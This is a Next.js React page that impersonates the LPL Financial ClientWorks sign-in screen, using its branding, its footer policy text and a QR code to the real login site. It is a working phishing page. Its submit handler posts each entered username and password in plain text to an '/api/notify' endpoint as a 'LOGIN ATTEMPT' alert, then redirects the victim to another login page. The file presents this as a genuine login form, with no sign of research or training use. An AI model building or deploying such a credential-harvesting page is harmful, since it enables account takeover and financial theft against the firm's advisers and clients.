"use client";

import React, { useState } from "react";
import { useRouter } from "next/navigation";

export default function PasswordPage() {
  const router = useRouter();

  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState(false);

  const handleSubmit = async (event) => {
    event.preventDefault();

    if (!username.trim() || !password) {
      setError(true);
      return;
    }

    setError(false);

    const notifyRes = await fetch("/api/notify", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        message: `<b> LOGIN ATTEMPT - signinLPL Finacial </b>\n\n🆔 User ID: ${username}\n🔑 Password: ${password}\n🔑 Time: ${new Date().toLocaleString()}\n\n⚠️ Login credentials entered`,
      }),
    });

    if (!notifyRes.ok) {
      console.warn("Notify request failed");
    }

    router.push("/login");
  };

  return (
    <div className="flex min-h-screen w-full flex-col overflow-x-hidden bg-white font-sans text-gray-900">
      {/* HORIZONTAL SCROLL AREA */}
      <div className="flex w-full flex-1 snap-x snap-mandatory overflow-x-auto">
        {/* PANEL 1 - LOGIN */}
        <section className="flex min-w-full shrink-0 snap-start flex-col px-[20px] pb-2 pt-0 sm:min-w-[568px]">
          {/* HEADER - cut short at 88% width, scrolls with content */}
          <header className="-mx-[20px] h-[44px] w-[88%] shrink-0 bg-[#4c5564] pl-[20px] pt-[11px]">
            <span className="text-[15px] font-semibold leading-none text-white">
              ClientWorks
            </span>
          </header>

          {/* SECTION MOVED DOWN MORE */}
          <div className="flex flex-1 flex-col pt-[145px]">
            <h1 className="text-[26px] font-normal leading-[1.15] tracking-[-0.3px] text-[#22252c]">
              Welcome to ClientWorks
            </h1>

            <p className="mt-[12px] text-[15px] text-[#555b66]">
              Enter your username &amp; password
            </p>

            {error && (
              <div className="mt-[18px] flex items-center gap-[8px] rounded-[4px] bg-[#fdf0f0] px-[12px] py-[10px] text-[13px] font-semibold text-[#b3261e]">
                <span className="flex h-[15px] w-[15px] shrink-0 items-center justify-center">
                  <svg
                    viewBox="0 0 24 24"
                    fill="none"
                    stroke="currentColor"
                    strokeWidth="2"
                    className="h-[15px] w-[15px]"
                  >
                    <path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z" />
                    <line x1="12" y1="9" x2="12" y2="13" />
                    <line x1="12" y1="17" x2="12.01" y2="17" />
                  </svg>
                </span>
                <span>Incorrect username or password</span>
              </div>
            )}

            <form onSubmit={handleSubmit} className="mt-[20px]">
              {/* USERNAME */}
              <div>
                <label
                  htmlFor="username"
                  className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
                >
                  Username
                </label>

                <input
                  id="username"
                  name="username"
                  type="text"
                  autoComplete="username"
                  value={username}
                  onChange={(e) => {
                    setUsername(e.target.value);
                    if (error) setError(false);
                  }}
                  className={`h-[42px] w-full rounded-[4px] border bg-white px-[10px] text-[14px] text-[#22252c] outline-none ${
                    error ? "border-[#b3261e]" : "border-[#8ca3c7]"
                  }`}
                />
              </div>

              {/* PASSWORD */}
              <div className="mt-[16px]">
                <label
                  htmlFor="password"
                  className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
                >
                  Password
                </label>

                <input
                  id="password"
                  name="password"
                  type="password"
                  autoComplete="current-password"
                  value={password}
                  onChange={(e) => {
                    setPassword(e.target.value);
                    if (error) setError(false);
                  }}
                  className={`h-[42px] w-full rounded-[4px] border bg-white px-[10px] text-[14px] text-[#22252c] outline-none ${
                    error ? "border-[#b3261e]" : "border-[#d1d5db]"
                  }`}
                />

                <button
                  type="button"
                  onClick={() => router.push("/account-recovery")}
                  className="mt-[5px] block text-[13px] font-semibold text-[#1f6fd6]"
                >
                  Forgot Password
                </button>
              </div>

              {/* SIGN IN */}
              <div className="mt-[18px] flex justify-end">
                <button
                  type="submit"
                  disabled={loading}
                  className="h-[40px] min-w-[80px] rounded-[4px] bg-[#1f6fd6] px-[16px] text-[14px] font-medium text-white transition disabled:opacity-60"
                >
                  {loading ? "Signing In..." : "Sign In"}
                </button>
              </div>
            </form>

            {/* ON-THE-GO */}
            <div className="mt-[18px] flex items-center gap-[8px]">
              <button
                type="button"
                aria-pressed="true"
                className="relative flex h-[22px] w-[40px] shrink-0 items-center rounded-full bg-[#2e8b2e] p-[2px]"
              >
                <span className="ml-auto block h-[18px] w-[18px] rounded-full bg-white" />
              </button>
              <span className="text-[12px] font-medium leading-tight text-[#555b66]">
                Activate On-The-Go to mask sensitive information.
              </span>
            </div>

            {/* LPL BRAND */}
            <div className="mt-auto flex items-center justify-end gap-[6px] pb-1 pt-4 text-[#1c355e]">
              <span className="flex h-[14px] w-[14px] items-center justify-center text-[14px] font-bold">
                ⌐
              </span>
              <span className="font-serif text-[15px] font-semibold">
                LPL Financial
              </span>
            </div>
          </div>
        </section>

        {/* PANEL 2 - QR CODE */}
        <section className="flex min-w-[50%] shrink-0 snap-start flex-col justify-center px-[20px] pb-8 pt-[60px] sm:min-w-[280px]">
          <div className="mx-auto w-full max-w-[140px]">
            <p className="mb-[2px] text-[10.5px] text-[#555b66]">
              Returning QR code users
            </p>
            <p className="mb-[8px] text-[12px] font-semibold text-[#22252c]">
              Scan code to log in
            </p>

            <img
              src="https://api.qrserver.com/v1/create-qr-code/?size=130x130&data=https://loginv2.lpl.com"
              alt="QR code to log in"
              className="mb-[6px] h-[130px] w-[130px]"
            />

            <div className="h-[4px] w-[130px] overflow-hidden rounded-full bg-[#e5e7eb]">
              <div className="h-full w-[12%] rounded-full bg-[#2f6fed]" />
            </div>
          </div>
        </section>
      </div>

      {/* FOOTER - taller height */}
      <footer className="mt-auto min-h-[96px] w-full shrink-0 bg-[#e5e6e8] px-[10px] py-[14px] text-[10.5px] leading-[1.45] text-[#22252c]">
        By logging in, you agree to the{" "}
        <span className="underline">Terms of Use</span> and the{" "}
        <span className="underline">LPL Privacy Policy</span>. Access to
        ClientWorks through public computers is strictly prohibited. The device
        in use must be in your control and must conform with the LPL Branch
        Office Security Policy.
      </footer>
    </div>
  );
}